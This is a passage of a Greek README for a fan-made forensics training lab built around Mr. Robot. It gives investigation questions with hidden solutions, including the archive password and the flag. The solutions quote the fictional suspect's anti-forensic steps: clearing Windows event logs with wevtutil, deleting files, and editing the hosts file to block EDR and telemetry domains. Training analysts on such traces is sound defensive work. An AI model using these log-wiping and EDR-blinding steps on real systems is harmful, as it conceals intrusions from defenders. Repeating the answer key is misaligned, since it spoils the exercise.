# Υπόθεση «FIVE/NINE»: εργαστήριο ψηφιακής εγκληματολογίας Mr. Robot

[English](README.md) · **Ελληνικά**

Νέα Υόρκη, Μάιος 2015. Εργάζεστε για το FBI. Τρία τεκμήρια (ο δίσκος ενός laptop, μια καταγραφή δικτύου και logs από servers) λένε την ίδια ιστορία. Πρέπει να βρείτε ποιος έκανε τι, και αν αυτός που κατηγορήθηκε για την πρώτη επίθεση είναι πράγματι ένοχος.

> **Fan-made και συνθετικό.** Το σενάριο δανείζεται ονόματα από τη σειρά *Mr. Robot* (USA Network, 2015–2019): Elliot Alderson, Darlene, fsociety, E Corp, Allsafe, Steel Mountain, Dark Army, Whiterose, Tyrell Wellick, Terry Colby, Gideon Goddard, Angela Moss, Coney Island. Λογαριασμοί, emails, domains, διευθύνσεις IP (περιοχές τεκμηρίωσης RFC 5737), σειριακοί αριθμοί, κωδικοί και διάλογοι γράφτηκαν από την αρχή για την άσκηση. Δεν περιέχεται υλικό της σειράς: καρέ, λογότυπα, η μάσκα της fsociety, διάλογοι ή μουσική.
>
> Δεν υπάρχει λειτουργικό κακόβουλο λογισμικό. Τα `fuxsocy_cfg.exe`, `svchost32.exe` και `ecorpdiag.sys` εμφανίζονται μόνο ως **ονόματα** μέσα σε artifacts. Το «API» του Raspberry Pi στο PCAP είναι φανταστικό και δεν περιγράφει πραγματική επίθεση σε συστήματα κλιματισμού (HVAC).

## Περιεχόμενα

1. [Η ιστορία μέχρι τώρα](#η-ιστορία-μέχρι-τώρα)
2. [Πριν ξεκινήσετε](#πριν-ξεκινήσετε)
3. [Μέρος 1: Δίσκος laptop (EV01)](#μέρος-1-δίσκος-laptop-ev01)
4. [Μέρος 2: Καταγραφή δικτύου (EV02)](#μέρος-2-καταγραφή-δικτύου-ev02)
5. [Μέρος 3: Logs της E Corp (EV03)](#μέρος-3-logs-της-e-corp-ev03)
6. [Η συνολική εικόνα](#η-συνολική-εικόνα)
7. [Αρχεία, περιορισμοί και άδειες](#αρχεία-περιορισμοί-και-άδειες)

## Η ιστορία μέχρι τώρα

Στις 14–15 Απριλίου 2015 η E Corp δέχεται επίθεση DDoS. Ο μηχανικός της Allsafe **Elliot Alderson** ερευνά τον server **CS30** και βρίσκει ένα rootkit και ένα αρχείο με όνομα `fsociety00.dat`. Η αναφορά του ρίχνει την ευθύνη στον CTO της E Corp, **Terry Colby**. Η πράκτορας του FBI **Dominique DiPierro** υποψιάζεται ότι η απόδοση ευθύνης είναι στημένη.

Στις 9 Μαΐου («day zero») η E Corp χάνει τα δεδομένα της: οι ταινίες με τα offline backups στο **Steel Mountain** καταστρέφονται και τα κεντρικά data centers κρυπτογραφούνται. Στις 12 Μαΐου το FBI κατάσχει ένα laptop σε ένα εγκαταλελειμμένο arcade στο Coney Island. Έχει επίσης στη διάθεσή του καταγραφή της σύνδεσης του arcade στο διαδίκτυο και logs από τους servers της E Corp.

**Τα ερωτήματα:** Ποιος χρησιμοποιούσε το laptop; Συνδέεται με το CS30, το Steel Mountain και το day zero; Ευσταθεί η κατηγορία κατά του Colby;

## Πριν ξεκινήσετε

### Πώς διαβάζεται ο οδηγός

Κάτω από κάθε ερώτηση υπάρχει κρυμμένη **Λύση**. Προσπαθήστε πρώτα μόνοι σας και μετά πατήστε για να ελέγξετε την απάντησή σας. Οι ερωτήσεις με 🌐 δεν απαντώνται μόνο από τα τεκμήρια· χρειάζεται αναζήτηση στο διαδίκτυο (για παράδειγμα μια τοποθεσία GPS, η χρονιά που άνοιξε ένα αξιοθέατο ή ο τίτλος ενός επεισοδίου). Δύο κωδικοί βρίσκονται μόνο με αυτόν τον τρόπο.

Για κάθε απάντηση σημειώστε: **Εύρημα · Πηγή/διαδρομή · Εργαλείο · Ώρα (UTC και EDT)**.

Μην εκτελείτε κανένα αρχείο που προέρχεται από τα τεκμήρια.

### Τεκμήρια και εργαλεία

| Μέρος | Τεκμήριο | Θέμα | Εργαλεία | Χρόνος | Ερωτήσεις |
|---|---|---|---|---|---|
| 1 | `evidence/EV01_FSOC-ARCADE-02.E01` | Δίσκος laptop | FTK Imager, Autopsy 4.2x, regipy ή Registry Explorer, CyberChef ή PowerShell, 7-Zip, χάρτης | 60–70′ | 20 |
| 2 | `evidence/EV02_FSOC-ARCADE_uplink_20150509.pcap` | Κίνηση δικτύου στις 9/5 (10.479 πακέτα, 5 συσκευές, κανονική και κακόβουλη κίνηση) | Wireshark 4.x, tshark/capinfos, CyberChef ή Python, 7-Zip | 40′ | 15 |
| 3 | `evidence/EV03_logs/` | Windows event logs (CS30) και logs Linux/Apache/MySQL/firewall | Event Viewer, PowerShell `Get-WinEvent`, EvtxECmd (προαιρετικά), `grep`/`awk`/`sort`/`uniq` σε Git Bash ή Linux | 45′ | 15 |

### Hashes (αλυσίδα επιμέλειας)

| Τεκμήριο | MD5 | SHA256 |
|---|---|---|
| Δεδομένα δίσκου EV01 (μέσα στο E01) | `36F0072D8B0B4386E4B1654031A9A4D0` | `286C9699A126F24458CD1DBB91F8430F9162836A1209A4CE327DDD173C9908B4` |
| Δεδομένα δίσκου EV01, SHA1 | `B00FA6F65929811D36C9F5D14D4DA931795215BA` | |
| `EV01_FSOC-ARCADE-02.E01` (το ίδιο το αρχείο) | `1BCD8D47809CC2D2FAC89678C070F949` | `CB37298A076BA8F618481E7BD96FDD6DC68A94073C20F84FEC75A966A55CE48C` |
| `EV02_FSOC-ARCADE_uplink_20150509.pcap` | `152381CE474256B2DC26590AC3B07FBA` | `D262EAAEB33BB8B637105BDBD6055A1792786C4193A8CFFA8354033936574023` |

Το E01 δημιουργήθηκε με FTK Imager 8.3.1.6 με Case `FBI-NY-2015-0509`, Evidence `EV01`, Examiner `FBI Cyber Division - SA D. DiPierro`. Η επαλήθευση (Verify) δίνει **Match** σε MD5 και SHA1.

### Ζώνες ώρας (διαβάστε το πρώτα)

Τα περισσότερα λάθη σε αυτή την άσκηση είναι λάθη ζώνης ώρας.

- Η υπόθεση εκτυλίσσεται στη Νέα Υόρκη: **EDT = UTC−4** για όλο το διάστημα Απριλίου–Μαΐου 2015.
- **Τοπική ώρα (EDT):** χρόνοι FAT32, EXIF, logs Linux (syslog, auth, Apache, MySQL), `cs30_conn.log`. Μόνο το Apache γράφει τη διαφορά ώρας (`-0400`).
- **UTC:** registry, ιστορικό Firefox/Tor, EVTX, PCAP.
- Στο Autopsy: Tools → Options → View → *Use another time zone* → **US/Eastern**.
- Το Event Viewer και το capinfos δείχνουν τις ώρες στη ζώνη του **δικού σας υπολογιστή**. Στο Event Viewer χρησιμοποιήστε την καρτέλα Details → `SystemTime`, που είναι σε UTC. Στο Wireshark ορίστε *View → Time Display Format → UTC Date and Time of Day*.

---

## Μέρος 1: Δίσκος laptop (EV01)

> **Ενημέρωση.** 12 Μαΐου 2015. Με ένταλμα, το FBI μπαίνει σε ένα «εγκαταλελειμμένο» arcade στο Coney Island και κατάσχει ένα laptop Dell με Windows 8.1. Τρεις μέρες νωρίτερα η E Corp έχασε ταυτόχρονα τα offline backups της στο Steel Mountain και τα κεντρικά data centers της. Έναν μήνα πριν, η αναφορά της Allsafe για τον server CS30 είχε ρίξει την ευθύνη στον CTO της E Corp, Terry Colby.

### Φάση Α: Παραλαβή και δομή δίσκου (περίπου 10′)

#### Ερ. 1.1 Επαληθεύστε την ακεραιότητα του E01 (MD5/SHA1). Ποια στοιχεία της υπόθεσης είναι αποθηκευμένα μέσα του;

**Βήματα:** FTK Imager → *File → Add Evidence Item → Image File* → `EV01_FSOC-ARCADE-02.E01`, μετά δεξί κλικ → *Verify Drive/Image*. Τα στιγμιότυπα N01–N04 δείχνουν πώς δημιουργήθηκε το E01 από την ακατέργαστη εικόνα `.dd`. Σωστή πρακτική είναι να δουλεύουμε σε αντίγραφο.

<details>
<summary>Λύση</summary>

![Create image - source](screenshots/N01_ftk_create_image_source.png)
![Evidence item information](screenshots/N02_ftk_evidence_item_info.png)
![Destination](screenshots/N03_ftk_image_destination.png)
![Create Image](screenshots/N04_ftk_create_image.png)
![Created](screenshots/N04b_ftk_image_created.png)
![Verify](screenshots/N05_ftk_e01_verify_match.png)

MD5 `36f0072d8b0b4386e4b1654031a9a4d0`, SHA1 `b00fa6f65929811d36c9f5d14d4da931795215ba`. Και τα δύο δίνουν **Match** (computed = stored = report). Case `FBI-NY-2015-0509`, Evidence `EV01`, Examiner `FBI Cyber Division - SA D. DiPierro`.

Το hash του **αρχείου** `.E01` είναι διαφορετικό, γιατί περιέχει συμπίεση και μεταδεδομένα. Αυτό που επαληθεύουμε είναι τα **δεδομένα** του δίσκου.
</details>

#### Ερ. 1.2 MBR ή GPT; Τύπος και LBA έναρξης του διαμερίσματος. Σύστημα αρχείων, label, serial, μέγεθος cluster. Οι χρόνοι είναι σε UTC;

<details>
<summary>Λύση</summary>

![MBR και ιδιότητες E01](screenshots/N06_ftk_e01_properties_mbr.png)
![Ιδιότητες FAT32](screenshots/N07_ftk_fat32_volume_properties.png)

Ο sector 0 τελειώνει σε `55 AA` και έχει καταχώριση διαμερίσματος στο `0x1BE`, άρα πρόκειται για **MBR**. Στο offset `0x1C2` ο τύπος είναι `0x0C` (FAT32 LBA). Η αρχή είναι `00 08 00 00`, δηλαδή **LBA 2048**. Σύστημα αρχείων **FAT32**, label **FSOCIETY**, Volume Serial **0509-2015**, cluster **4.096 bytes**. Το *UTC Timestamps: False* σημαίνει ότι οι χρόνοι FAT είναι σε **τοπική** ώρα (EDT).
</details>

#### Ερ. 1.3 Όνομα υπολογιστή, λειτουργικό, RegisteredOwner/Organization, χρήστης και SID, ημερομηνία εγκατάστασης (UTC).

<details>
<summary>Λύση</summary>

![OS info](screenshots/A02_autopsy_os_info.png)
![regipy system info](screenshots/T07_regipy_system_info.png)

Υπολογιστής **FSOC-ARCADE-02**, **Windows 8.1 Pro** (build 9600). Ως RegisteredOwner δηλώνεται **`sam`** αντί για πραγματικό όνομα, και ως Organization **`fun society`**. Είναι τα πρώτα ψευδώνυμα που συναντάμε. Ο χρήστης είναι ο **`elliot`**, με SID `S-1-5-21-1137105526-2015050900-3721183344-1001` (ProfileList· φαίνεται και στο Run Programs). Το InstallDate `1427767451` αντιστοιχεί σε **2015-03-31 02:04:11 UTC** (30/3, 22:04 EDT).
</details>

#### Ερ. 1.4 Ζώνη ώρας, τελευταίο κλείσιμο, διεύθυνση IP και DHCP domain.

<details>
<summary>Λύση</summary>

Από το στιγμιότυπο T07: ζώνη `Eastern Standard Time` με ActiveTimeBias 240 λεπτά, δηλαδή EDT/UTC−4. ShutdownTime **2015-05-12 03:41:37 UTC**, δηλαδή 11/5 στις 23:41 EDT, λίγες ώρες πριν την έφοδο. IP **10.0.42.17** από τον DHCP server `10.0.42.1`, domain **`funsociety.lan`**. Είναι το δίκτυο του arcade, το ίδιο που βλέπουμε στο EV02 (PCAP).
</details>

### Φάση Β: Συσκευές, δίκτυα, τοποθεσίες (περίπου 15′)

#### Ερ. 1.5 Ποιες συσκευές USB συνδέθηκαν (serial, γράμμα δίσκου, label, χρόνοι); Ποια σχετίζεται με το Steel Mountain και γιατί;

<details>
<summary>Λύση</summary>

![USB στο Autopsy](screenshots/A03_autopsy_usb_devices.png)
![Χρόνοι USBSTOR](screenshots/T05_regipy_usbstor_times.png)

| Συσκευή | Serial | Γράμμα / Label | Χρόνοι (UTC) |
|---|---|---|---|
| Transcend RDF5 card reader (microSD) | `000000001536` | E: / **STLMTN** | πρώτη 2015-04-27 01:14:07 (26/4, 21:14 EDT) · τελευταία 04-28 03:02:51 · αφαίρεση 03:40:12 |
| Kingston DataTraveler G4 | `001CC0EC3460B941C7A10E3F` | F: / **ROBOT** | πρώτη 04-02 23:30:02 · τελευταία 05-11 02:08:44 · αφαίρεση 02:31:09 |
| Nexus 5 (MTP) | `LGH81120150509` | | 04-18 23:55 (`setupapi.dev.log`) |

Ύποπτη είναι η κάρτα **STLMTN**. Στο ιστορικό του PowerShell (Ερ. 1.18) υπάρχουν οι εντολές `Set-Volume -NewFileSystemLabel STLMTN` και `Copy-Item thermo.py E:\boot\`: ο χρήστης ετοίμαζε την κάρτα SD του Raspberry Pi (βλ. Ερ. 1.17, Win32DiskImager).
</details>

#### Ερ. 1.6 Σε ποια δίκτυα Wi-Fi συνδέθηκε το laptop; Ποια το τοποθετούν στο Steel Mountain και στην Allsafe, και πότε;

<details>
<summary>Λύση</summary>

![Wi-Fi](screenshots/T04_regipy_wifi_profiles.png)

`SOFTWARE\...\NetworkList\Profiles` (οι τιμές SYSTEMTIME είναι σε **τοπική** ώρα):
- **SteelMountain-Visitor**: 28/4/2015, 14:05:12 → 14:50:31 EDT. Το laptop βρισκόταν επί τόπου κατά την «ξενάγηση».
- **ALLSAFE-GUEST**: 15/4, 01:30 → 02:55 EDT. Είναι ακριβώς το διάστημα του περιστατικού στο CS30.
- Επίσης `funsociety` (το arcade) και `Bean&Byte_FreeWiFi` (2/5).
</details>

#### Ερ. 1.7 🌐 Πού τραβήχτηκε η φωτογραφία «home base»; Τι είναι αυτό το σημείο στον πραγματικό κόσμο;

<details>
<summary>Λύση</summary>

![EXIF GPS](screenshots/A13_autopsy_exif_gps.png)
![OSM](screenshots/W01_osm_gps_coney_island.png)
![Eldorado](screenshots/W05_untappedcities_eldorado_arcade.png)

Η `IMG_20150418_201733.jpg` έχει GPS **40.57523, −73.98052**. Στον χάρτη (OpenStreetMap ή Google Maps) αντιστοιχεί στη γωνία **Surf Avenue & Bowery, Coney Island, Brooklyn**, δίπλα στο *Eldorado Plaza* και βόρεια του *Deno's Wonder Wheel Amusement Park*. Το UserComment γράφει «home base. the sign is missing letters». Με αναζήτηση «Mr. Robot fsociety arcade filming location» βρίσκουμε ότι το εξωτερικό του αρχηγείου της fsociety γυρίστηκε στο **Eldorado Arcade** του Coney Island.

Άλλες φωτογραφίες: το Raspberry Pi και η κάρτα STLMTN (στο σπίτι, 26/4)· μια **βιβλιοθήκη ταινιών «vault B. racks 7-12 = E Corp»** και μια **κάρτα επισκέπτη** (Steel Mountain, 28/4)· το ψάρι «qwerty» (3/5)· η Times Square στις 9/5, 22:58, «they're watching it on every screen».
</details>

#### Ερ. 1.8 Το Autopsy δείχνει ότι η φωτογραφία του arcade τραβήχτηκε στις 13:17. Είναι σωστό; Πώς βρίσκετε την πραγματική ώρα;

<details>
<summary>Λύση</summary>

Όχι. Το EXIF `DateTimeOriginal` (`2015:04:18 20:17:33`) **δεν έχει ζώνη ώρας**, οπότε το Autopsy το ερμηνεύει στη ζώνη του υπολογιστή του αναλυτή. Η σωστή ώρα προκύπτει από το πεδίο **`OffsetTimeOriginal = -04:00`** (π.χ. με `exiftool -a -G1`) και από το όνομα του αρχείου: **18/4/2015 20:17:33 EDT = 19/4 00:17:33 UTC**.

Το δίδαγμα: επιβεβαιώνουμε πάντα τους χρόνους EXIF από δεύτερη πηγή.
</details>

### Φάση Γ: Web, ψευδώνυμο, Steel Mountain (περίπου 10′)

#### Ερ. 1.9 Με ποιο ψευδώνυμο και ποια εταιρεία κλείστηκε η επίσκεψη στο Steel Mountain; Ημερομηνία και ώρα του ραντεβού;

<details>
<summary>Λύση</summary>

![Form autofill](screenshots/A07_autopsy_form_autofill_sam_sepiol.png)
![Web history](screenshots/A05_autopsy_web_history.png)
![Web search](screenshots/A06_autopsy_web_search.png)

Στο ιστορικό φορμών του Firefox υπάρχουν τα **Sam Sepiol**, εταιρεία **Sepiol Holdings LLC**, `sam.sepiol@cypherbox.net`, `+1-646-555-0199`, tour_date `04/28/2015`. Συμπληρώθηκαν στις 25/4, 20:12 EDT. Το ιστορικό του browser δείχνει *Tour confirmed – Tue Apr 28, 2:00 PM* (ref `T-0428-117`, ίδια τιμή με το cookie `visitor_ref`).

Νωρίτερα έγιναν οι αναζητήσεις «steel mountain secure storage new york», «raspberry pi 2 hvac thermostat controller bacnet» και «sam sepiol». Κατέβηκαν το φυλλάδιο του Steel Mountain (που αργότερα **διαγράφηκε**), το Raspbian και το Win32DiskImager.
</details>

#### Ερ. 1.10 🌐 Είναι πράγματι βίντεο το `Videos\eps1.4_3xpl0its.wmv`; Τι σχέση έχει το όνομά του με τη σειρά (επεισόδιο, ημερομηνία προβολής, θέμα);

<details>
<summary>Λύση</summary>

![Extension mismatch](screenshots/A12_autopsy_ext_mismatch.png)
![PNG header](screenshots/N10_ftk_wmv_is_png_hex.png)
![Επεισόδια](screenshots/W03_wikipedia_mr_robot_s1_episodes.png)

Η υπογραφή του αρχείου είναι `89 50 4E 47` (**PNG**), όχι ASF/WMV. Το Autopsy το επισημαίνει ως *Extension Mismatch*. Αν το εξαγάγετε και το μετονομάσετε σε `.png`, βλέπετε ένα χειρόγραφο σχέδιο «SM-NY1 Floor 2»: Tape Vault B (E Corp racks 7-12), Climate Ctrl, «Pi goes here (behind panel)», κάμερες.

Το όνομα του αρχείου είναι ακριβώς ο τίτλος του **5ου επεισοδίου της 1ης σεζόν, «eps1.4_3xpl0its.wmv»**, που προβλήθηκε στις **22/7/2015**. Σε αυτό ο Elliot μπαίνει στο Steel Mountain με «human exploits». Το κρυμμένο σχέδιο είναι ένα διακριτικό easter egg του ARG.
</details>

### Φάση Δ: Το CS30 και η παγίδα για τον Colby (περίπου 12′)

#### Ερ. 1.11 Τι βρέθηκε στον server CS30; Ποιον ενοχοποίησε η αναφορά του χρήστη και με ποιο τεχνικό επιχείρημα;

<details>
<summary>Λύση</summary>

![Λίστα emails](screenshots/A14_autopsy_email_list.png)
![Gideon](screenshots/A15_autopsy_email_gideon_cs30.png)
![Τελικές σημειώσεις](screenshots/N09_ftk_cs30_notes_live.png)

Ο Gideon Goddard (CEO της Allsafe) γράφει στις 15/4, 13:02 EDT για το αρχείο **`fsociety00.dat`** στο CS30 και ρωτά «Who or what is fsociety?». Στις 16/4, 13:14 ο Elliot απαντά με συνημμένο το `cs30_incident_notes.txt`. Το συμπέρασμά του: η εξερχόμενη σύνδεση πηγαίνει στο **198.51.100.84**, μια οικιακή γραμμή του **Terry Colby** (CTO της E Corp), και προτείνει να ενημερωθεί το FBI.

Ο Elliot συνδέθηκε στο CS30 μέσω RDP: `mstsc /v:10.31.7.30` (RunMRU), με UsernameHint `ALLSAFE\ealderson`.
</details>

#### Ερ. 1.12 Ανακτήστε το διαγραμμένο έγγραφο στο `Documents`. Τι αποκαλύπτει για την αναφορά της Ερ. 1.11;

<details>
<summary>Λύση</summary>

![Διαγραμμένο ORIG](screenshots/N08_ftk_deleted_cs30_notes_orig.png)

Το `Documents\cs30_incident_notes_ORIG.txt` εμφανίζεται με κόκκινο Χ στο FTK (η εγγραφή FAT ξεκινά με `0xE5`). Δημιουργήθηκε στις 15/4, 02:12 EDT και το περιεχόμενό του ανακτάται ολόκληρο. Γράφει ότι η πραγματική διεύθυνση C2/egress στο log ήταν η **203.0.113.22** («that's them»). Ο Elliot **κράτησε** το `.dat` και **άλλαξε τη γραμμή του log και το readme** ώστε να δείχνουν το 198.51.100.84, δηλαδή τον Colby, «που υπέγραψε το Washington Township cover-up».

Ένα `.lnk` στο Recent δείχνει σε αυτό το αρχείο, άρα ανοίχτηκε. Η διαγραφή φαίνεται και στο ιστορικό του PowerShell (Ερ. 1.18).

**Η κατηγορία κατά του Colby είναι κατασκευασμένη.** Τη διεύθυνση 203.0.113.22 θα τη συναντήσουμε ξανά στο PCAP (Ερ. 2.4) και στα logs (Μέρος 3).
</details>

#### Ερ. 1.13 Ποιοι συμμετέχουν στο κανάλι IRC; Περιγράψτε τα στάδια του σχεδίου με ημερομηνίες.

<details>
<summary>Λύση</summary>

![IRC](screenshots/N12_ftk_hexchat_fsociety_log.png)

Το αρχείο είναι το `AppData\Roaming\HexChat\logs\fsoc\#fsociety.log` (ώρες σε EDT). Συμμετέχουν οι **samsepi0l** (ο χρήστης· το επιβεβαιώνει το `Software\HexChat\LastNick`), **mr_robot**, **D0loresH4ze**, **trenton**, **romero** και **mobley**.

Πώς εξελίσσεται το σχέδιο:
- 17/4: ο samsepi0l άφησε το αρχείο στο CS30 και «το έστρεψε στον Colby».
- 21/4: στόχος οι ταινίες backup στο **Steel Mountain SM-NY1**, μέσω του δικτυωμένου ελεγκτή κλιματισμού. Κάποιος πρέπει να μπει ως «πελάτης».
- 28/4: «Pi is behind the panel in climate ctrl, floor 2».
- 5/5: «Dark Army said yes»· η κρυπτογράφηση των κεντρικών συστημάτων θα γίνει την ίδια ώρα, «05/09».
- 10/5: «E Corp is dark», «wipe the arcade boxes».
</details>

#### Ερ. 1.14 🌐 Ποιος είναι ο «DA_cisco» και ποιος ο «WR»; Ποιος είναι ο ρόλος του WR στη σειρά;

<details>
<summary>Λύση</summary>

![DA_cisco](screenshots/N13_ftk_hexchat_da_cisco_log.png)
![Πρωταγωνιστές](screenshots/W04_wikipedia_mr_robot_cast.png)

Στο `da_cisco.log` (4/5, 03:10 EDT) ο σύνδεσμος γράφει «WR is interested. keep the Colby story alive… stage two is ours. you never see the keys».

**DA = Dark Army**, η κινεζική ομάδα χάκερ της σειράς. **WR = Whiterose**, η ηγέτιδά της. Σύμφωνα με τη Wikipedia, στη σειρά η Whiterose είναι ταυτόχρονα Υπουργός Κρατικής Ασφάλειας της Κίνας με το όνομα **Zhi Zhang**. Ο Cisco είναι ο σύνδεσμος της Dark Army στις ΗΠΑ.
</details>

#### Ερ. 1.15 Ποιο προσωπικό κίνητρο κρύβεται πίσω από την επιλογή του Colby;

<details>
<summary>Λύση</summary>

![Angela](screenshots/A16_autopsy_email_angela_washington_township.png)

Στις 24/4, 12:40 EDT η Angela Moss γράφει ότι συνέλαβαν τον Colby, «τον ίδιο που υπέγραψε τα memos του Washington Township», και αναφέρει τη μητέρα της και τον πατέρα του Elliot. Αν το συνδυάσουμε με τη διαγραμμένη σημείωση (Ερ. 1.12) και με την αναζήτηση «washington township e corp leak lawsuit» της 15/4 στις 02:58, το κίνητρο είναι **εκδίκηση, και η αίσθηση δικαιοσύνης**, για τη διαρροή τοξικών αποβλήτων.
</details>

#### Ερ. 1.16 Ποιο στέλεχος της E Corp προσέγγισε τον χρήστη και τι του πρότεινε; Τι υπάρχει στον Κάδο Ανακύκλωσης (διαδρομές, χρόνοι, περιεχόμενο);

<details>
<summary>Λύση</summary>

![Tyrell](screenshots/A17_autopsy_email_tyrell_wellick.png)
![Κάδος Ανακύκλωσης](screenshots/A09_autopsy_recycle_bin.png)

Ο **Tyrell Wellick**, SVP Technology της E Corp (2/5, 20:31 EDT): «Η E Corp θα χρειαστεί σύντομα νέο CTO… όσους με βοηθήσουν τώρα θα τους θυμάμαι».

Στον Κάδο Ανακύκλωσης υπάρχουν δύο αρχεία:
- `C:\Users\elliot\Documents\Tyrell Wellick.vcf`, διαγράφηκε 11/5 στις 23:15:20 EDT. Η κάρτα επαφής έχει τη σημείωση «knows about CS30. wants in. DO NOT TRUST».
- `C:\Users\elliot\Pictures\whiteboard_dayzero.png`, διαγράφηκε στις 23:14:51 EDT. Είναι το σχέδιο «DAY ZERO 05.09»: Pi → HVAC, κρυπτογράφηση από την DA, «CS30 log → points at COLBY», «after: wipe…».

Η τρίτη εγγραφή (`-slack`) είναι το slack space του αρχείου, που το Autopsy εμφανίζει χωρίς διαδρομή.
</details>

### Φάση Ε: Εκτέλεση και αντι-εγκληματολογία (περίπου 12′)

#### Ερ. 1.17 Τι εκτελέστηκε από αφαιρούμενο μέσο και πότε; Ποια δύο artifacts το αποδεικνύουν; Ποια άλλα σημαντικά προγράμματα εκτελέστηκαν;

<details>
<summary>Λύση</summary>

![BAM](screenshots/A04_autopsy_run_programs_bam.png)
![UserAssist](screenshots/T03_regipy_userassist_rot13.png)

Το **`F:\fuxsocy_cfg.exe`** (στο stick «ROBOT») εκτελέστηκε μία φορά στις **2015-05-11 02:12:30 UTC** (10/5, 22:12:30 EDT). Αποδείξεις:
1. **UserAssist** (ROT13 `S:\shkfbpl_pst.rkr`, runs=1).
2. **BAM** (`\Device\HarddiskVolume5\fuxsocy_cfg.exe`).
3. Επιπλέον, ένα `.lnk` στο Recent.

Το email της Darlene (8/5: «bring the stick with the cfg tool») εξηγεί τον λόγο.

Άλλες εκτελέσεις: **Win32DiskImager** στις 27/4, 01:31:50 UTC (εγγραφή της microSD του Pi), **mstsc** στις 15/4, 05:42 UTC (RDP στο CS30), 7-Zip στις 10/5, 01:07 UTC (δημιουργία του `keys.7z`), Tor Browser στις 10/5, 03:58 UTC.
</details>

#### Ερ. 1.18 Ποιες ενέργειες αντι-εγκληματολογίας έγιναν (PowerShell, hosts); Ποιο λάθος έκανε ο χρήστης;

<details>
<summary>Λύση</summary>

![Ιστορικό PowerShell](screenshots/N14_ftk_powershell_history.png)
![hosts](screenshots/N15_ftk_hosts_modified.png)

Στο `ConsoleHost_history.txt` (PSReadLine) υπάρχουν:
- **Προετοιμασία:** `Set-Volume … STLMTN`, `Copy-Item thermo.py E:\boot\`, `Test-NetConnection 10.31.7.30 -Port 3389`, `7z a -mhe=on -p … keys.7z`.
- **Συγκάλυψη:** `Remove-Item cs30_incident_notes_ORIG.txt`, `Remove-Item SteelMountain_brochure.pdf`, `Remove-Item Documents\pi -Recurse`, `wevtutil cl Security/System/"Windows PowerShell"`.
- **Το λάθος:** η τελευταία εντολή ήταν **`Clear-History`**. Αυτή σβήνει μόνο τη μνήμη της τρέχουσας συνεδρίας, **όχι** το αρχείο του PSReadLine. Γι' αυτό διαβάζουμε όλο το ιστορικό.

Επιπλέον, το αρχείο **`hosts`** τροποποιήθηκε στις 10/5, 22:40:12 EDT. Στέλνει τα `edr.allsafe.com`, `update.allsafe.com` και `telemetry.e-corp-usa.com` στο `0.0.0.0`, ώστε τα εργαλεία EDR να μην μπορούν να αναφέρουν τίποτα.

Οι διαγραφές **απέτυχαν**: το FAT κρατά τις εγγραφές `0xE5` και ο Κάδος κρατά τα αρχεία `$R`.
</details>

#### Ερ. 1.19 Βρείτε το κρυφό αρχείο στο `AppData\Local\Temp` και αποκωδικοποιήστε το. Τι αποκαλύπτει;

<details>
<summary>Λύση</summary>

![Κρυφό αρχείο](screenshots/N11_ftk_hidden_temp_base64.png)
![Base64](screenshots/T01_base64_decode_hidden_note.png)

Το `~s3p10l.tmp` έχει το χαρακτηριστικό DOS **Hidden = True**. Περιέχει Base64 (CyberChef → *From Base64*). Μετά την αποκωδικοποίηση δίνει:
1. Την ψεύτικη ταυτότητα **Sam Sepiol / Sepiol Holdings LLC** και τον κωδικό ξενάγησης `T-0428-117`.
2. Το hint για το `keys.7z`: «ο μεγάλος τροχός που φαίνεται από την πόρτα του arcade, CamelCase χωρίς κενά, και μετά η χρονιά που πρωτογύρισε».
3. «if they take the box: say nothing, call D».
</details>

#### Ερ. 1.20 🌐 Ανοίξτε το `Documents\backup\keys.7z`. Ποιος είναι ο κωδικός, πώς τον βρήκατε και τι περιέχει; Δώστε το FLAG.

<details>
<summary>Λύση</summary>

![Wonder Wheel](screenshots/W02_wikipedia_wonder_wheel.png)
![7-Zip](screenshots/T02_7zip_decrypt_keys.png)

Το αρχείο είναι 7z με AES-256 και κρυπτογραφημένα headers (`-mhe=on`), οπότε χωρίς κωδικό δεν φαίνονται ούτε τα ονόματα των αρχείων. Συνδυάζουμε την Ερ. 1.7 (το arcade στη Surf Ave δίπλα στο **Wonder Wheel**) με τη Wikipedia: το Wonder Wheel άνοιξε στις **30 Μαΐου 1920**. Ο κωδικός είναι **`WonderWheel1920`**.

Το `five_nine.txt` περιγράφει τα στάδια:
1. Το Pi στο Steel Mountain (Vault B) καταστρέφει τις ταινίες.
2. Η Dark Army κρυπτογραφεί τα κεντρικά συστήματα την ίδια ώρα· τα κλειδιά τα κρατά η WR.
3. Το broadcast στις 22:00.

**FLAG: `FSOC{d4y_z3r0_th3_t4p3s_4r3_g0n3}`**. Το `wr_contact.txt` επιβεβαιώνει: DA liaison DA_cisco, principal WR.
</details>

### Χρονολόγιο Μέρους 1

| UTC | EDT | Γεγονός | Πηγή |
|---|---|---|---|
| 2015-03-31 02:04 | 03-30 22:04 | Εγκατάσταση Windows 8.1 (owner «sam») | SOFTWARE |
| 04-15 05:30–06:55 | 04-15 01:30–02:55 | Wi-Fi ALLSAFE-GUEST, RDP στο CS30, σημειώσεις ORIG (02:12) και τελικές (02:31) | NetworkList, RunMRU, FAT |
| 04-16 17:14 | 04-16 13:14 | Αναφορά στον Gideon: «Colby» | Sent mbox |
| 04-17 – 05-05 | | IRC #fsociety: σχέδιο για Steel Mountain και Dark Army | HexChat logs |
| 04-27 01:14 – 04-28 03:40 | 04-26 21:14 – 04-27 23:40 | Κάρτα STLMTN, Win32DiskImager | USBSTOR, BAM |
| 04-28 18:05–18:50 | 04-28 14:05–14:50 | Wi-Fi SteelMountain-Visitor, φωτογραφίες του vault, κάρτα «Sam Sepiol» | NetworkList, EXIF |
| 05-03 00:31 | 05-02 20:31 | Email από τον Tyrell Wellick | Inbox |
| 05-10 01:07 | 05-09 21:07 | Δημιουργία keys.7z | FAT, BAM, ιστορικό PS |
| 05-10 02:58 | 05-09 22:58 | Φωτογραφία Times Square, «on every screen» | EXIF |
| 05-11 02:12 | 05-10 22:12 | Εκτέλεση F:\fuxsocy_cfg.exe | UserAssist, BAM |
| 05-11 02:40 | 05-10 22:40 | Τροποποίηση hosts | FAT |
| 05-12 03:14–03:30 | 05-11 23:14–23:30 | Κάδος (whiteboard, vcf), wevtutil, Clear-History | $I, ιστορικό PS |
| 05-12 03:41 | 05-11 23:41 | Τελευταίο κλείσιμο | SYSTEM |

---

## Μέρος 2: Καταγραφή δικτύου (EV02)

